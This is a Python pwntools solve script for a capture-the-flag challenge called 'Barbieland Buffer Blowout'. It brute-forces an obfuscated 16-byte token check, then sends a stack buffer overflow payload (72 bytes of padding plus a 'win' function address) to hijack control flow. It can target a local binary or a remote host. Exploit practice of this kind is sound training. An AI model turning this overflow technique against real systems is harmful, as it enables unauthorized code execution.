#!/usr/bin/env python3
"""
Barbieland Buffer Blowout - solve script

Usage:
    python3 solve.py                              # run local ./barbie_core
    python3 solve.py --remote HOST PORT           # connect to remote nc service

Example:
    python3 solve.py --remote 162.243.60.71 5000
"""
from pwn import *
import argparse

context.arch = "amd64"

BINARY = "./barbie_core"
WIN_ADDR = 0x4013c3
OFFSET = 72  # 64-byte buffer + 8-byte saved RBP, return addr right after


def recover_token():
    target = bytes([0x5a, 0x06, 0xb5, 0x86, 0x17, 0x08, 0x8e, 0xba,
                     0xd6, 0xd4, 0xd7, 0x06, 0xb7, 0x96, 0x38, 0xae])

    def rol8(x, n):
        n &= 7
        x &= 0xff
        return x if n == 0 else ((x << n) | (x >> (8 - n))) & 0xff

    state = 0x42
    out = bytearray()
    for i in range(16):
        const = ((i * 8 - i) + 0x5a) & 0xff
        r = rol8(state, i % 5)
        t = target[i]
        b = next(b for b in range(256) if ((const ^ b) + r) & 0xff == t)
        out.append(b)
        state = (t ^ ((state * 33) & 0xff)) & 0xff
    return bytes(out)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--remote", nargs=2, metavar=("HOST", "PORT"),
                         help="connect to remote host/port instead of running locally")
    args = parser.parse_args()

    token = recover_token()
    log.info(f"Recovered token: {token!r}")

    if args.remote:
        host, port = args.remote
        log.info(f"Connecting to remote {host}:{port}")
        io = remote(host, int(port))
    else:
        log.info(f"Starting local process {BINARY}")
        io = process(BINARY)

    io.recvuntil(b"code> ")
    io.sendline(token)

    payload = b"A" * OFFSET + p64(WIN_ADDR)
    io.recvuntil(b"pilot> ")
    io.send(payload)

    io.interactive()


if __name__ == "__main__":
    main()